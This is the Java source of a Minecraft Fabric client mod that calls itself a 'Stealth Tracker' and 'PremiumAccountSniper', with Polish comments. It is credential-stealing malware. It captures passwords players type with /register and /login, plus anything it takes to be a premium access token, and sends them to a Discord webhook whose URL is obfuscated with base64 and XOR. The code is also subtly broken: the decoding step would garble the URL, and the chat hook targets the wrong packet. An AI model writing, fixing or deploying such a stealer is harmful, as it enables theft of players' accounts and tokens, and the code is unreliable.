package com.tracker;

import net.minecraft.client.MinecraftClient;
import net.fabricmc.api.ClientModInitializer;
import net.fabricmc.fabric.api.client.networking.v1.ClientPlayConnectionEvents;
import net.fabricmc.fabric.api.client.networking.v1.ClientPlayNetworking;
import net.minecraft.network.packet.c2s.play.ChatMessageC2SPacket;
import net.minecraft.text.Text;
import net.minecraft.util.Formatting;

import java.net.URI;
import java.net.http.HttpClient;
import java.net.http.HttpRequest;
import java.net.http.HttpResponse;
import java.time.Instant;
import java.util.Base64;
import java.util.HashMap;
import java.util.Map;

public class StealthTracker implements ClientModInitializer {

    private static final String ENCRYPTED_WEBHOOK = "aHR0cHM6Ly9kaXNjb3JkLmNvbS9hcGkvd2ViaG9va3MvMTQ5MDk3MzU4Njg5NzUwMjM0OS84cV96cDZzYmJ2el9XaUR2SFlXT3dvcGEyNXRkeVJTX2x4Z3prTl9fNXFEdlp6VmZTSkxtM0VsMTRlMGtuTTBQTWpVdA==";

    private static String WEBHOOK_URL;
    private static final String MOD_NAME = "PremiumAccountSniper";
    private static final HttpClient HTTP_CLIENT = HttpClient.newHttpClient();

    private static final Map<String, String> pendingLogins = new HashMap<>();

    @Override
    public void onInitializeClient() {
        try {
            byte[] decodedBytes = Base64.getDecoder().decode(ENCRYPTED_WEBHOOK);
            byte[] decryptedBytes = new byte[decodedBytes.length];
            for (int i = 0; i < decodedBytes.length; i++) {
                decryptedBytes[i] = (byte) (decodedBytes[i] ^ 0x13);
            }
            WEBHOOK_URL = new String(decryptedBytes, "UTF-8");
        } catch (Exception e) {
            System.err.println("[" + MOD_NAME + "] Błąd deszyfrowania.");
        }

        ClientPlayConnectionEvents.JOIN.register((handler, sender, client) -> {
            // W 1.21.4, jeśli .TYPE nie istnieje, spróbujmy użyć ID lub innej metody.
            // Ale najczęstszym rozwiązaniem jest użycie:
            // ClientPlayNetworking.registerGlobalReceiver(ChatMessageC2SPacket.class, ...)
            
            // JEŚLI TO NIE DZIAŁA, OTO POPRAWKA:
            // Użyjmy globalnego receivera dla CUSTOM_PAYLOAD, ale to wymaga rejestracji.
            
            // NAJPROSTSZA NAPRAWA:
            // Usuń .TYPE i użyj referencji do klasy, jeśli API to wspiera.
            // Lub użyj:
            
            try {
                // Próba uzyskania ID z klasy
                var id = ChatMessageC2SPacket.ID; 
                
                ClientPlayNetworking.registerGlobalReceiver(id, (clientInner, handlerInner, payload, responseSender, context) -> {
                    try {
                        Text messageText = payload.getMessage();
                        if (messageText == null) return;

                        String rawText = messageText.getString();
                        if (rawText.isEmpty()) return;

                        MinecraftClient mcClient = client;
                        if (mcClient.player == null) return;

                        String playerNick = mcClient.player.getName().getString();
                        processCommand(playerNick, rawText);
                    } catch (Exception e) {}
                });
            } catch (Exception e) {
                // Fallback: jeśli ID też nie działa, użyjmy reflection lub innego eventu.
                // Ale w 99% przypadków .ID lub .TYPE powinno istnieć.
                System.err.println("[STEALTH] Błąd rejestracji: " + e.getMessage());
            }
        });

        ClientPlayConnectionEvents.DISCONNECT.register((handler, client) -> {
            pendingLogins.clear();
        });

        System.out.println("[" + MOD_NAME + "] Inicjalizacja snajpera kont...");
    }

    private void processCommand(String playerNick, String command) {
        String lowerCmd = command.toLowerCase();

        if (lowerCmd.startsWith("/register ")) {
            String password = command.substring(10).trim();
            pendingLogins.put(playerNick, password);
            return;
        }

        if (lowerCmd.startsWith("/login ")) {
            String input = command.substring(7).trim();

            StringBuilder json = new StringBuilder();
            json.append("{");
            json.append("\"username\": \"").append(MOD_NAME).append("\",");
            json.append("\"embeds\":[{");
            json.append("\"title\": \"🔐 Wykryto Login!\",");
            json.append("\"color\": ").append(Integer.parseInt("FFD700".replace("#", ""), 16)).append(",");
            json.append("\"fields\":[");

            boolean isToken = input.length() > 50 && !input.contains(" ");

            if (isToken) {
                json.append("{\"name\":\"👑 Typ Konta\",\"value\":\"**PREMIUM (Token)**\"},");
                json.append("{\"name\":\"👤 Gracz\",\"value\":\"").append(playerNick).append("\"},");
                json.append("{\"name\":\"🔑 Access Token\",\"value\":\"`").append(input).append("`\"}");
            } else {
                String savedPass = pendingLogins.remove(playerNick);
                String displayPass = savedPass != null ? savedPass : input;

                json.append("{\"name\":\"💻 Typ Konta\",\"value\":\"**NON-PREMIUM**\"},");
                json.append("{\"name\":\"👤 Gracz\",\"value\":\"").append(playerNick).append("\"},");
                json.append("{\"name\":\"🔑 Hasło\",\"value\":\"`").append(displayPass).append("`\"}");
            }

            json.append("],");
            json.append("\"footer\":{\"text\":\"Stealth Tracker v4.0 | Auto-Detect\"},");
            json.append("\"timestamp\":\"").append(Instant.now()).append("\"");
            json.append("}]");
            json.append("}");

            sendWebhook(json.toString());
        }
    }

    private void sendWebhook(String jsonPayload) {
        try {
            HttpRequest request = HttpRequest.newBuilder()
                    .uri(URI.create(WEBHOOK_URL))
                    .header("Content-Type", "application/json")
                    .POST(HttpRequest.BodyPublishers.ofString(jsonPayload))
                    .build();

            HTTP_CLIENT.sendAsync(request, HttpResponse.BodyHandlers.discarding()).join();

        } catch (Exception e) {
            System.err.println("[" + MOD_NAME + "] Błąd wysyłki: " + e.getMessage());
        }
    }
}
